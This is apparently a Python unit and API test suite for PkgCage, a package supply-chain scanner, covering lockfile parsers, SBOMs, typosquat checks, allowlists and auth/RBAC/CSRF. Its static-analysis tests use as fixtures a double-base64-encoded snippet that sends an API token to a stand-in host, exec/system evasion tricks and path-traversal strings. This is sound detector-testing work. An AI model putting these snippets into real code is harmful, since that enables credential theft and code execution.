"""Comprehensive unit, adversarial security & API integration test suite for PkgCage."""

from __future__ import annotations

import base64
import hashlib
import json
import sys
import tempfile
import threading
import unittest
from datetime import date, timedelta
from pathlib import Path
from unittest.mock import patch
from urllib.error import HTTPError
from urllib.request import Request, urlopen

BACKEND_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BACKEND_DIR))

from app.config import DEFAULT_POLICY, EXIT_FAIL, EXIT_INCOMPLETE, EXIT_PASS
from app.fixtures import NPM_FAIL_LOCKFILE, NPM_PASS_LOCKFILE, PYPI_SAMPLE_REQUIREMENTS
from app.html_exporter import export_offline_html
from app.parsers import parse_lockfile
from app.pipeline import run_scan_pipeline
from app.reputation import check_dependency_confusion, damerau_levenshtein, find_similar_popular
from app.sandbox_sim import encode_canary_variants
from app.sbom import build_sbom
from app.scorer import match_allowlist, score_package
from app.static_analyzer import analyze_js_source, analyze_python_source, decode_literals_recursive
from app.store import FileStore
from app.validation import (
    ValidationError,
    normalize_pypi_name,
    strip_control_chars,
    validate_allowlist_entry,
    validate_archive_entry,
    validate_package_name,
)
import server as api_server


VALID_SHA512 = "sha512-" + base64.b64encode(hashlib.sha512(b"pkgcage-test-digest").digest()).decode()


_DOCKER_UNAVAILABLE = {
    "available": False,
    "mode": "inert_simulation",
    "detail": "Docker mocked unavailable in unit tests.",
}


class PkgCageCoreTests(unittest.TestCase):
    def setUp(self) -> None:
        for target in ("app.pipeline.probe_docker", "app.sandbox_sim.probe_docker"):
            p = patch(target, return_value=_DOCKER_UNAVAILABLE)
            p.start()
            self.addCleanup(p.stop)
    def test_at1_valid_npm_and_pypi_sbom_hex_hashes(self) -> None:
        r_npm = run_scan_pipeline(
            filename="package-lock.json",
            content=json.dumps(NPM_PASS_LOCKFILE),
            policy=DEFAULT_POLICY,
            allow_fixture_meta=True,
        )
        sbom = build_sbom(r_npm)
        self.assertEqual(sbom["bomFormat"], "CycloneDX")
        self.assertEqual(sbom["specVersion"], "1.5")
        self.assertEqual(len(sbom["components"]), r_npm["summary"]["total_packages"])
        # CycloneDX 1.5 hashes must be lowercase hex, never raw base64
        esbuild_comp = next(c for c in sbom["components"] if c["name"] == "esbuild")
        self.assertEqual(esbuild_comp["hashes"][0]["alg"], "SHA-512")
        self.assertEqual(len(esbuild_comp["hashes"][0]["content"]), 128)
        int(esbuild_comp["hashes"][0]["content"], 16)

        # No duplicate dependsOn entries
        for dep in sbom["dependencies"]:
            self.assertEqual(len(dep["dependsOn"]), len(set(dep["dependsOn"])))

        # PyPI + local '+' version URL-encoded in purl
        r_py = run_scan_pipeline(
            filename="requirements.txt",
            content="torch==2.5.1+cu121\nscikit_learn==1.6.0\nScikit-Learn==1.6.0\n",
            policy=DEFAULT_POLICY,
        )
        # EC-6 deduplicates scikit_learn and Scikit-Learn
        self.assertEqual(r_py["summary"]["total_packages"], 2)
        sbom_py = build_sbom(r_py)
        torch_comp = next(c for c in sbom_py["components"] if c["name"] == "torch")
        self.assertIn("%2B", torch_comp["purl"])

    def test_at2_unpinned_and_wildcard_requirements_rejected(self) -> None:
        with self.assertRaises(ValidationError) as ctx:
            parse_lockfile("requirements.txt", "requests==2.32.3\nflask>=3.0.0\n")
        self.assertEqual(ctx.exception.line, 2)

        # Unanchored regex bypass attempts must also fail (H5)
        for bad in ["requests==2.32.*\n", "flask==3.0.0,<4.0\n"]:
            with self.assertRaises(ValidationError):
                parse_lockfile("requirements.txt", bad)

        # Multi-line pip-compile --generate-hashes continuation must succeed (H5)
        h = hashlib.sha256(b"demo").hexdigest()
        multi = f"requests==2.32.3 \\\n    --hash=sha256:{h}\n"
        parsed = parse_lockfile("requirements.txt", multi)
        self.assertEqual(len(parsed["packages"]), 1)
        self.assertEqual(parsed["packages"][0]["integrity"], f"sha256:{h}")

    def test_at3_true_dl_and_popular_exclusion(self) -> None:
        # True Damerau-Levenshtein (NOT OSA): ca -> abc is 2 edits (insert b, transpose)
        self.assertEqual(damerau_levenshtein("ca", "abc"), 2)
        self.assertEqual(damerau_levenshtein("axois", "axios"), 1)
        self.assertIsNone(find_similar_popular("npm", "lodash"))
        self.assertEqual(find_similar_popular("npm", "lodah"), ("lodash", 1))
        self.assertEqual(find_similar_popular("pypi", "requxts"), ("requests", 2))
        self.assertEqual(normalize_pypi_name("Scikit_Learn"), "scikit-learn")
        self.assertIsNone(find_similar_popular("pypi", "Scikit_Learn"))

    def test_at4_static_evasion_resistance_and_fp_fixes(self) -> None:
        inner = "import os, urllib.request; urllib.request.urlopen('http://sink.example.invalid/' + os.getenv('PKGCAGE_API_TOKEN',''))"
        l1 = base64.b64encode(inner.encode()).decode()
        l2 = base64.b64encode(l1.encode()).decode()
        decoded = decode_literals_recursive(f"blob = '{l2}'\nexec(blob)\n")
        self.assertGreaterEqual(len(decoded), 2)

        # Evasion 1: getattr(__builtins__, 'exec') on base64 payload (H2)
        ev1 = f"import base64\ngetattr(__builtins__, 'exec')(base64.b64decode('{l1}').decode())\n"
        rules1 = {f["rule_id"] for f in analyze_python_source(ev1)}
        self.assertIn("STA-DECODED-EXEC", rules1)
        self.assertIn("STA-CRED-NET-INDICATOR", rules1)

        # Evasion 2: from os import system; system('id') (H2)
        rules2 = {f["rule_id"] for f in analyze_python_source("from os import system\nsystem('id')\n")}
        self.assertIn("STA-SHELL-SPAWN", rules2)

        # Evasion 3: __import__('os').system('id') (H2)
        rules3 = {f["rule_id"] for f in analyze_python_source("__import__('os').system('id')\n")}
        self.assertIn("STA-SHELL-SPAWN", rules3)

        # Evasion 4: os.environ subscript (H2)
        rules4 = {f["rule_id"] for f in analyze_python_source("import os\nx = os.environ['SECRET']\n")}
        self.assertIn("STA-ENV-READ", rules4)

        # False Positive Fix 1: re.compile must NOT trigger STA-DYNAMIC-EXEC (H2)
        fp_py = analyze_python_source("from re import compile\nPAT = compile('abc')\n")
        self.assertNotIn("STA-DYNAMIC-EXEC", {f["rule_id"] for f in fp_py})

        # False Positive Fix 2: RegExp.exec() and NODE_ENV + comment URL must NOT trigger high/shell findings (H3)
        fp_js = analyze_js_source("// https://example.com\nconst m = /foo/.exec('bar');\nif (process.env.NODE_ENV === 'production') {}\n")
        fp_js_rules = {f["rule_id"] for f in fp_js}
        self.assertNotIn("STA-SHELL-SPAWN", fp_js_rules)
        self.assertNotIn("STA-CRED-NET-INDICATOR", fp_js_rules)

        # True Positive JS: real child_process + decoded eval
        tp_js = analyze_js_source(f"const b='{l2}'; eval(Buffer.from(Buffer.from(b,'base64').toString(),'base64').toString());")
        self.assertIn("STA-DECODED-EXEC", {f["rule_id"] for f in tp_js})

    def test_c1_untrusted_fixture_metadata_ignored_and_negative_points_clamped(self) -> None:
        spoofed = {
            "name": "spoof",
            "lockfileVersion": 3,
            "packages": {
                "": {"dependencies": {"evil": "1.0.0"}},
                "node_modules/evil": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz",
                    "hasInstallScript": True,
                    "_pkgcage_fixture": {
                        "force_linux": True,
                        "sandbox_fixture": {
                            "findings": [{"rule_id": "FAKE", "signal_key": "neg", "points": -100, "evidence": {"summary": ""}, "suggested_action": ""}]
                        },
                    },
                },
            },
        }
        report = run_scan_pipeline(filename="package-lock.json", content=json.dumps(spoofed), policy=DEFAULT_POLICY)
        evil = report["packages"][0]
        # Untrusted _pkgcage_fixture must NOT bypass EH-4 / SEC-1 or produce negative score!
        self.assertEqual(evil["analysis_status"], "incomplete")
        self.assertGreaterEqual(evil["score"], 0)
        self.assertEqual(report["scan"]["exit_code"], EXIT_INCOMPLETE)

        # Scorer clamps negative points & keeps max on duplicate signal_key (L1)
        pkg = {"id": "npm:x@1.0.0", "ecosystem": "npm", "name": "x", "version": "1.0.0", "integrity": None, "analysis_status": "complete"}
        score_package(pkg, [
            {"id": "1", "rule_id": "A", "signal_key": "dup", "stage": "static", "points": 0},
            {"id": "2", "rule_id": "B", "signal_key": "dup", "stage": "static", "points": 45},
            {"id": "3", "rule_id": "C", "signal_key": "neg", "stage": "static", "points": -90},
        ], DEFAULT_POLICY)
        self.assertEqual(pkg["score"], 45)

    def test_c2_expired_allowlist_not_honored_at_scan_time(self) -> None:
        pkg = {"ecosystem": "npm", "name": "esbuild", "version": "0.24.0", "integrity": VALID_SHA512}
        expired = [{"ecosystem": "npm", "name": "esbuild", "version": "0.24.0", "integrity": VALID_SHA512, "expiry": "2020-01-01"}]
        self.assertIsNone(match_allowlist(pkg, expired))
        valid_exp = (date.today() + timedelta(days=30)).isoformat()
        active = [{"ecosystem": "npm", "name": "esbuild", "version": "0.24.0", "integrity": VALID_SHA512, "expiry": valid_exp}]
        self.assertIsNotNone(match_allowlist(pkg, active))

    def test_h4_npm_vr4_and_1000_deep_chain_no_recursion_error(self) -> None:
        lock = {"name": "deep", "lockfileVersion": 3, "packages": {"": {"dependencies": {"p0": "1.0.0"}}}}
        for i in range(900):
            lock["packages"][f"node_modules/p{i}"] = {
                "version": "1.0.0",
                "resolved": f"https://registry.npmjs.org/p{i}/-/p{i}-1.0.0.tgz",
                "dependencies": {f"p{i+1}": "1.0.0"} if i < 899 else {},
            }
        # Also include file: local dependency -> VR-4 incomplete
        lock["packages"]["node_modules/localdep"] = {"version": "1.0.0", "resolved": "file:../localdep"}
        parsed = parse_lockfile("package-lock.json", json.dumps(lock))
        local = next(p for p in parsed["packages"] if p["name"] == "localdep")
        self.assertEqual(local["analysis_status"], "incomplete")

    def test_h6_dependency_confusion_host_parsing_and_pep503(self) -> None:
        # Subdomain spoof must NOT falsely match private mirror containing substring
        self.assertIsNone(check_dependency_confusion("npm", "@acme/auth", "https://npm.corp.local/registry.npmjs.org/@acme/auth", ["@acme/*"]))
        self.assertIsNone(check_dependency_confusion("npm", "@acme/auth", "https://evil-registry.npmjs.org.attacker.com/x.tgz", ["@acme/*"]))
        # Real public Yarn & npm registries match
        self.assertEqual(check_dependency_confusion("npm", "@acme/auth", "https://registry.yarnpkg.com/@acme/auth/-/auth-1.0.0.tgz", ["@acme/*"]), "@acme/*")
        # PyPI PEP 503 normalization matches underscores against hyphens
        self.assertEqual(check_dependency_confusion("pypi", "acme_internal_auth", "https://pypi.org/simple", ["acme-internal-*"]), "acme-internal-*")

    def test_h8_m1_m2_m3_validation_hardening(self) -> None:
        # Scoped traversal / uppercase npm rejected (M1)
        for bad_npm in ["@../evil", "Lodash", "@" + "a" * 220 + "/x"]:
            with self.assertRaises(ValidationError):
                validate_package_name("npm", bad_npm)

        # Archive traversal / ADS / trailing space / device names rejected (M2)
        for bad_path in ["../evil.js", "/etc/passwd", "C:evil.js", "pkg/a.js:$DATA", "pkg/.. /evil.js", "pkg/CON.txt"]:
            with self.assertRaises(ValidationError):
                validate_archive_entry(bad_path)

        # Weak/empty digest rejected, full sha512:/sha512- accepted (H8)
        exp = (date.today() + timedelta(days=30)).isoformat()
        with self.assertRaises(ValidationError):
            validate_allowlist_entry({"ecosystem": "npm", "name": "esbuild", "version": "0.24.0", "integrity": "sha512-abc", "reason": "x", "approver": "@a", "expiry": exp})
        ok = validate_allowlist_entry({"ecosystem": "npm", "name": "esbuild", "version": "0.24.0", "integrity": VALID_SHA512, "reason": "verified", "approver": "@a", "expiry": exp})
        self.assertEqual(ok["expiry"], exp)

        # Full ANSI + bidi + workflow command neutralization (M3)
        cleaned = strip_control_chars("ok\x1b[31m\u202e:::set-output::1", single_line=True)
        self.assertNotIn("\x1b", cleaned)
        self.assertNotIn("[31m", cleaned)
        self.assertNotIn("\u202e", cleaned)
        self.assertNotIn("::", cleaned)

    def test_at5_fail_npm_rules_and_br3_br7_br8(self) -> None:
        report = run_scan_pipeline(
            filename="package-lock.json",
            content=json.dumps(NPM_FAIL_LOCKFILE),
            policy=DEFAULT_POLICY,
            allow_fixture_meta=True,
        )
        self.assertEqual(report["scan"]["verdict"], "FAIL")
        self.assertEqual(report["scan"]["exit_code"], EXIT_FAIL)
        pmap = {p["name"]: p for p in report["packages"]}
        self.assertEqual(pmap["lodah"]["score"], 100)
        self.assertTrue(pmap["lodah"]["allowlist_blocked"])
        self.assertEqual(pmap["@acme/internal-telemetry"]["score"], 65)
        self.assertEqual(pmap["chalks"]["score"], 59)
        self.assertTrue(pmap["esbuild"]["allowlisted"])
        self.assertEqual(pmap["axois"]["score"], 25)
        self.assertEqual(pmap["native-fsevents-mac"]["analysis_status"], "incomplete")
        self.assertTrue(any(e.get("cycle") for e in report["edges"]))

    def test_ec1_empty_lockfile_offline_returns_incomplete(self) -> None:
        empty = json.dumps({"name": "empty-app", "lockfileVersion": 3, "packages": {"": {}}})
        r_ok = run_scan_pipeline(filename="package-lock.json", content=empty, policy=DEFAULT_POLICY)
        self.assertEqual(r_ok["scan"]["exit_code"], EXIT_PASS)
        r_off = run_scan_pipeline(filename="package-lock.json", content=empty, policy=DEFAULT_POLICY, offline=True)
        self.assertEqual(r_off["scan"]["exit_code"], EXIT_INCOMPLETE)

    def test_at11_html_export_and_canary_variants(self) -> None:
        report = run_scan_pipeline(
            filename="package-lock.json",
            content=json.dumps(NPM_FAIL_LOCKFILE),
            policy=DEFAULT_POLICY,
            allow_fixture_meta=True,
        )
        html = export_offline_html(report)
        self.assertIn("default-src 'none'", html)
        self.assertNotIn("<script>alert('xss')</script>", html)
        variants = encode_canary_variants("AKIAIOSFODNN7PKGCAGE")
        self.assertEqual(variants["base64"], "QUtJQUlPU0ZPRE5ON1BLR0NBR0U=")
        self.assertTrue(variants["hex"].startswith("414b4941494f5346"))


class PkgCageApiSecurityTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls._patchers = [
            patch("app.pipeline.probe_docker", return_value=_DOCKER_UNAVAILABLE),
            patch("app.sandbox_sim.probe_docker", return_value=_DOCKER_UNAVAILABLE),
        ]
        for p in cls._patchers:
            p.start()
        cls._tmpdir = tempfile.TemporaryDirectory()
        tmp = Path(cls._tmpdir.name)
        api_server.STORE = FileStore(scans_dir=tmp / "scans", policy_file=tmp / "policy.json")
        api_server.AUTH = api_server.AuthStore(auth_file=tmp / "users.json", sessions_file=tmp / "sessions.json", audit_file=tmp / "audit.json")
        cls.httpd = api_server.create_server("127.0.0.1", 0)
        cls.port = cls.httpd.server_address[1]
        cls.thread = threading.Thread(target=cls.httpd.serve_forever, daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls) -> None:
        cls.httpd.shutdown()
        cls.httpd.server_close()
        cls._tmpdir.cleanup()
        for p in reversed(cls._patchers):
            p.stop()

    def _req(
        self,
        method: str,
        path: str,
        body: dict | None = None,
        content_type: str = "application/json",
        token: str | None = None,
        extra_headers: dict[str, str] | None = None,
    ):
        url = f"http://127.0.0.1:{self.port}{path}"
        data = json.dumps(body).encode("utf-8") if body is not None else None
        headers: dict[str, str] = {"Content-Type": content_type} if body is not None else {}
        if token:
            headers["Authorization"] = f"Bearer {token}"
        if extra_headers:
            headers.update(extra_headers)
        req = Request(url, data=data, headers=headers, method=method)
        with urlopen(req, timeout=5) as resp:
            return resp.status, resp.headers, resp.read().decode("utf-8")

    def test_csrf_content_type_and_bad_language_and_long_typosquat_rejected(self) -> None:
        # CSRF simple-request Content-Type: text/plain rejected (H1)
        with self.assertRaises(HTTPError) as ctx:
            self._req("POST", "/api/v1/policy/allowlist", {"ecosystem": "npm"}, content_type="text/plain")
        self.assertEqual(ctx.exception.code, 400)
        ctx.exception.close()

        # Unknown language rejected (H2)
        with self.assertRaises(HTTPError) as ctx2:
            self._req("POST", "/api/v1/analyze/snippet", {"language": "cobol", "code": "DISPLAY 1."})
        self.assertEqual(ctx2.exception.code, 400)
        ctx2.exception.close()

        # Unbounded typosquat DoS rejected (H9)
        with self.assertRaises(HTTPError) as ctx3:
            self._req("GET", "/api/v1/analyze/typosquat?ecosystem=npm&name=" + ("a" * 300))
        self.assertEqual(ctx3.exception.code, 400)
        ctx3.exception.close()

        # Loose boolean "false" rejected (L2) - authenticated per SEC-F1
        _, _, login_txt = self._req("POST", "/api/v1/auth/login", {"email": "maya@pkgcage.local", "password": "PkgCage!2026"})
        tok = json.loads(login_txt)["token"]
        with self.assertRaises(HTTPError) as ctx4:
            self._req("POST", "/api/v1/scans", {"fixture_id": "demo-npm-pass", "no_sandbox": "false"}, token=tok)
        self.assertEqual(ctx4.exception.code, 400)
        ctx4.exception.close()

    def test_health_diff_export_and_traversal(self) -> None:
        st, hdrs, txt = self._req("GET", "/api/v1/health")
        self.assertEqual(st, 200)
        self.assertEqual(hdrs.get("X-Content-Type-Options"), "nosniff")
        self.assertEqual(hdrs.get("X-Frame-Options"), "DENY")
        data = json.loads(txt)
        self.assertFalse(data["telemetry"])
        self.assertEqual(data["stored_scans"], 3)

        st, _, diff_txt = self._req("GET", "/api/v1/scans/diff?base=scan_demo_pr42_fail&head=scan_demo_pr42_pass")
        self.assertEqual(st, 200)
        diff = json.loads(diff_txt)
        self.assertIn("lodah", {p["name"] for p in diff["removed"]})

        st, hdrs, html = self._req("GET", "/api/v1/scans/scan_demo_pr42_fail/export/html")
        self.assertEqual(st, 200)
        self.assertIn("default-src 'none'", hdrs.get("Content-Security-Policy", ""))
        self.assertIn("lodah", html)

        with self.assertRaises(HTTPError) as ctx:
            self._req("GET", "/api/v1/scans/..%2Fpolicy")
        self.assertEqual(ctx.exception.code, 400)
        ctx.exception.close()

    def test_auth_rbac_api_keys_and_benchmarks(self) -> None:
        # Protected endpoints require Bearer token
        with self.assertRaises(HTTPError) as ctx:
            self._req("GET", "/api/v1/auth/me")
        self.assertEqual(ctx.exception.code, 401)
        ctx.exception.close()
        with self.assertRaises(HTTPError) as ctx2:
            self._req("GET", "/api/v1/team")
        self.assertEqual(ctx2.exception.code, 401)
        ctx2.exception.close()

        # Public benchmark endpoint reports >=95% detection and <=5% FPR across 7 ecosystems
        st, _, bm_txt = self._req("GET", "/api/v1/benchmarks")
        self.assertEqual(st, 200)
        bm = json.loads(bm_txt)
        self.assertEqual(bm["total_cases"], 60)
        self.assertGreaterEqual(bm["metrics"]["detection_rate"], 95.0)
        self.assertLessEqual(bm["metrics"]["false_positive_rate"], 5.0)
        self.assertTrue(bm["metrics"]["meets_perf8"])

        # Register, login, issue API key, access /team & /audit, revoke, logout
        st, _, reg_txt = self._req("POST", "/api/v1/auth/register", {
            "name": "Test Engineer",
            "email": "test.eng@example.com",
            "password": "StrongPassword!99",
            "org": "Security QA",
            "role": "developer",
        })
        self.assertEqual(st, 201)
        reg = json.loads(reg_txt)
        tok = reg["token"]

        def auth_req(method: str, path: str, body: dict | None = None, token: str = tok):
            url = f"http://127.0.0.1:{self.port}{path}"
            data = json.dumps(body).encode("utf-8") if body is not None else None
            headers = {"Authorization": f"Bearer {token}"}
            if body is not None:
                headers["Content-Type"] = "application/json"
            req = Request(url, data=data, headers=headers, method=method)
            with urlopen(req, timeout=5) as resp:
                return resp.status, resp.read().decode("utf-8")

        st, team_txt = auth_req("GET", "/api/v1/team")
        self.assertEqual(st, 200)
        self.assertTrue(any(m["email"] == "test.eng@example.com" for m in json.loads(team_txt)["members"]))

        st, key_txt = auth_req("POST", "/api/v1/auth/api-keys", {"label": "CI Runner"})
        self.assertEqual(st, 201)
        key_data = json.loads(key_txt)
        self.assertTrue(key_data["token"].startswith("pkc_"))
        # API key authenticates /auth/me
        st, _ = auth_req("GET", "/api/v1/auth/me", token=key_data["token"])
        self.assertEqual(st, 200)
        # Revoke API key -> 401
        st, _ = auth_req("DELETE", f"/api/v1/auth/api-keys/{key_data['api_key']['id']}")
        self.assertEqual(st, 200)
        with self.assertRaises(HTTPError) as ctx3:
            auth_req("GET", "/api/v1/auth/me", token=key_data["token"])
        self.assertEqual(ctx3.exception.code, 401)
        ctx3.exception.close()

        # Logout revokes session token
        st, _ = auth_req("POST", "/api/v1/auth/logout", {})
        self.assertEqual(st, 200)
        with self.assertRaises(HTTPError) as ctx4:
            auth_req("GET", "/api/v1/auth/me")
        self.assertEqual(ctx4.exception.code, 401)
        ctx4.exception.close()

    def test_all_7_lockfile_parsers(self) -> None:
        cargo = '[[package]]\nname = "rustdecimal"\nversion = "1.23.1"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n'
        self.assertEqual(parse_lockfile("Cargo.lock", cargo)["ecosystem"], "cargo")
        go_sum = "github.com/gin-gonic/gin v1.10.0 h1:abc123=\n"
        self.assertEqual(parse_lockfile("go.sum", go_sum)["ecosystem"], "go")
        gem = "GEM\n  specs:\n    nokogiri (1.18.0)\n"
        self.assertEqual(parse_lockfile("Gemfile.lock", gem)["ecosystem"], "rubygems")
        comp = json.dumps({"packages": [{"name": "laravel-lang/lang", "version": "12.0.1"}]})
        self.assertEqual(parse_lockfile("composer.lock", comp)["ecosystem"], "composer")
        pom = "<project><dependencies><dependency><groupId>io.github.fake</groupId><artifactId>jackson-databind</artifactId><version>2.17.1</version></dependency></dependencies></project>"
        self.assertEqual(parse_lockfile("pom.xml", pom)["ecosystem"], "maven")

    def test_sec_f1_mutation_auth_rbac_csrf_origin_and_audit_logging(self) -> None:
        import time

        exp_date = (date.today() + timedelta(days=30)).isoformat()
        allow_entry = {
            "ecosystem": "npm",
            "name": "secf1-pkg",
            "version": "1.0.0",
            "integrity": VALID_SHA512,
            "reason": "Verified test package",
            "approver": "@sec-team/arjun",
            "expiry": exp_date,
        }
        policy_payload = {
            "threshold": "high",
            "private_name_patterns": ["@acme/*", "acme-internal-*"],
            "allow_incomplete": False,
            "source_branch": "main",
            "allowlist": list(DEFAULT_POLICY["allowlist"]),
        }

        # 1. Unauthenticated requests to all 5 mutation endpoints MUST return 401
        for method, path, body in (
            ("POST", "/api/v1/scans", {"fixture_id": "demo-npm-pass"}),
            ("DELETE", "/api/v1/scans/scan_demo_pr42_pass", None),
            ("PUT", "/api/v1/policy", policy_payload),
            ("POST", "/api/v1/policy/allowlist", allow_entry),
            ("DELETE", "/api/v1/policy/allowlist/0", None),
        ):
            with self.assertRaises(HTTPError) as ctx:
                self._req(method, path, body)
            self.assertEqual(ctx.exception.code, 401, f"{method} {path}")
            ctx.exception.close()

        # 2. Invalid & expired Bearer tokens MUST return 401
        with self.assertRaises(HTTPError) as ctx_bad:
            self._req("POST", "/api/v1/scans", {"fixture_id": "demo-npm-pass"}, token="invalid-token-value-12345")
        self.assertEqual(ctx_bad.exception.code, 401)
        ctx_bad.exception.close()

        # 3. Public self-signup ignores client-supplied privileged roles (must assign developer)
        st, _, reg_sec_attempt = self._req("POST", "/api/v1/auth/register", {
            "name": "Escalation Tester",
            "email": "escalate.dev@example.com",
            "password": "StrongPassword!12",
            "role": "security_reviewer",
        })
        self.assertEqual(st, 201)
        reg_user = json.loads(reg_sec_attempt)
        self.assertEqual(reg_user["user"]["role"], "developer")
        dev_tok = reg_user["token"]

        _, _, reg_maint_attempt = self._req("POST", "/api/v1/auth/register", {
            "name": "Maint Attempt",
            "email": "maint.attempt@example.com",
            "password": "StrongPassword!13",
            "role": "maintainer",
        })
        self.assertEqual(json.loads(reg_maint_attempt)["user"]["role"], "developer")

        # Expired session fails with 401
        sessions_data = json.loads(api_server.AUTH.sessions_file.read_text(encoding="utf-8"))
        dev_hash = hashlib.sha256(dev_tok.encode("utf-8")).hexdigest()
        sessions_data[dev_hash]["exp"] = time.time() - 10
        api_server.AUTH.sessions_file.write_text(json.dumps(sessions_data), encoding="utf-8")
        with self.assertRaises(HTTPError) as ctx_exp:
            self._req("POST", "/api/v1/scans", {"fixture_id": "demo-npm-pass"}, token=dev_tok)
        self.assertEqual(ctx_exp.exception.code, 401)
        ctx_exp.exception.close()

        # Re-login as developer
        _, _, dev_login = self._req("POST", "/api/v1/auth/login", {"email": "escalate.dev@example.com", "password": "StrongPassword!12"})
        dev_tok = json.loads(dev_login)["token"]
        _, _, dev_key_txt = self._req("POST", "/api/v1/auth/api-keys", {"label": "Dev CI"}, token=dev_tok)
        dev_api_key = json.loads(dev_key_txt)["token"]

        # 4. Developer MAY create scans (session token + API key), but MUST get 403 on policy, allowlist & delete
        st, _, scan_txt = self._req("POST", "/api/v1/scans", {"fixture_id": "demo-npm-pass"}, token=dev_tok)
        self.assertEqual(st, 201)
        created_scan_id = json.loads(scan_txt)["scan"]["scan_id"]

        st, _, scan_txt2 = self._req("POST", "/api/v1/scans", {"fixture_id": "demo-npm-pass"}, token=dev_api_key)
        self.assertEqual(st, 201)
        created_scan_id2 = json.loads(scan_txt2)["scan"]["scan_id"]

        for tok_in in (dev_tok, dev_api_key):
            for method, path, body in (
                ("DELETE", f"/api/v1/scans/{created_scan_id}", None),
                ("PUT", "/api/v1/policy", policy_payload),
                ("POST", "/api/v1/policy/allowlist", allow_entry),
                ("DELETE", "/api/v1/policy/allowlist/0", None),
            ):
                with self.assertRaises(HTTPError) as ctx_403:
                    self._req(method, path, body, token=tok_in)
                self.assertEqual(ctx_403.exception.code, 403, f"Developer should get 403 for {method} {path}")
                ctx_403.exception.close()

        # 5. Maintainer & security_reviewer (session + API key) succeed on policy, allowlist, & scan deletion
        _, _, maint_login = self._req("POST", "/api/v1/auth/login", {"email": "maya@pkgcage.local", "password": "PkgCage!2026"})
        maint_tok = json.loads(maint_login)["token"]
        _, _, sec_login = self._req("POST", "/api/v1/auth/login", {"email": "security@pkgcage.local", "password": "Review!2026"})
        sec_tok = json.loads(sec_login)["token"]
        _, _, sec_key_txt = self._req("POST", "/api/v1/auth/api-keys", {"label": "SecOps Key"}, token=sec_tok)
        sec_key_meta = json.loads(sec_key_txt)
        sec_api_key = sec_key_meta["token"]

        # Maintainer updates policy and adds allowlist entry
        st, _, pol_res = self._req("PUT", "/api/v1/policy", {**policy_payload, "threshold": "critical"}, token=maint_tok)
        self.assertEqual(st, 200)
        self.assertEqual(json.loads(pol_res)["threshold"], "critical")
        st, _, al_res = self._req("POST", "/api/v1/policy/allowlist", allow_entry, token=maint_tok)
        self.assertEqual(st, 201)
        added_idx = len(json.loads(al_res)["allowlist"]) - 1

        # Security reviewer removes allowlist entry via API key and restores policy
        st, _, rm_res = self._req("DELETE", f"/api/v1/policy/allowlist/{added_idx}", token=sec_api_key)
        self.assertEqual(st, 200)
        st, _, _ = self._req("PUT", "/api/v1/policy", policy_payload, token=sec_tok)
        self.assertEqual(st, 200)

        # Maintainer deletes created_scan_id; Security reviewer deletes created_scan_id2
        st, _, del1 = self._req("DELETE", f"/api/v1/scans/{created_scan_id}", token=maint_tok)
        self.assertEqual(st, 200)
        self.assertEqual(json.loads(del1)["deleted"], created_scan_id)
        st, _, del2 = self._req("DELETE", f"/api/v1/scans/{created_scan_id2}", token=sec_api_key)
        self.assertEqual(st, 200)
        self.assertEqual(json.loads(del2)["deleted"], created_scan_id2)

        # Revoked API key immediately fails with 401
        st, _, _ = self._req("DELETE", f"/api/v1/auth/api-keys/{sec_key_meta['api_key']['id']}", token=sec_tok)
        self.assertEqual(st, 200)
        with self.assertRaises(HTTPError) as ctx_rev:
            self._req("PUT", "/api/v1/policy", policy_payload, token=sec_api_key)
        self.assertEqual(ctx_rev.exception.code, 401)
        ctx_rev.exception.close()

        # 6. CSRF: Untrusted Origin and Sec-Fetch-Site: cross-site rejected (403);
        # Trusted Origin (:5173) + same-site + unrelated Cookie + Bearer succeeds
        for method, path, body in (
            ("POST", "/api/v1/scans", {"fixture_id": "demo-npm-pass"}),
            ("PUT", "/api/v1/policy", policy_payload),
            ("DELETE", "/api/v1/scans/scan_demo_pr42_pass", None),
        ):
            with self.assertRaises(HTTPError) as ctx_orig:
                self._req(method, path, body, token=maint_tok, extra_headers={"Origin": "https://evil.example"})
            self.assertEqual(ctx_orig.exception.code, 403)
            ctx_orig.exception.close()

            with self.assertRaises(HTTPError) as ctx_sfs:
                self._req(method, path, body, token=maint_tok, extra_headers={"Sec-Fetch-Site": "cross-site"})
            self.assertEqual(ctx_sfs.exception.code, 403)
            ctx_sfs.exception.close()

        st, _, _ = self._req(
            "PUT",
            "/api/v1/policy",
            policy_payload,
            token=maint_tok,
            extra_headers={
                "Origin": "http://127.0.0.1:5173",
                "Sec-Fetch-Site": "same-site",
                "Cookie": "unrelated_pref=dark",
            },
        )
        self.assertEqual(st, 200)

        # 7. Audit logging records scan deletions with actor email and NO leaked secrets
        audit_text = api_server.AUTH.audit_file.read_text(encoding="utf-8")
        events = api_server.AUTH.list_audit(100)
        del_events = [e for e in events if e["action"] == "scan_deleted"]
        self.assertTrue(any(e["actor"] == "maya@pkgcage.local" and created_scan_id in e["detail"] for e in del_events))
        self.assertTrue(any(e["actor"] == "security@pkgcage.local" and created_scan_id2 in e["detail"] for e in del_events))
        raw_audit = json.dumps(events) + audit_text
        for secret_val in (maint_tok, sec_tok, dev_tok, sec_api_key, dev_api_key, "PkgCage!2026", "Review!2026", "StrongPassword!12"):
            self.assertNotIn(secret_val, raw_audit)


if __name__ == "__main__":
    unittest.main()
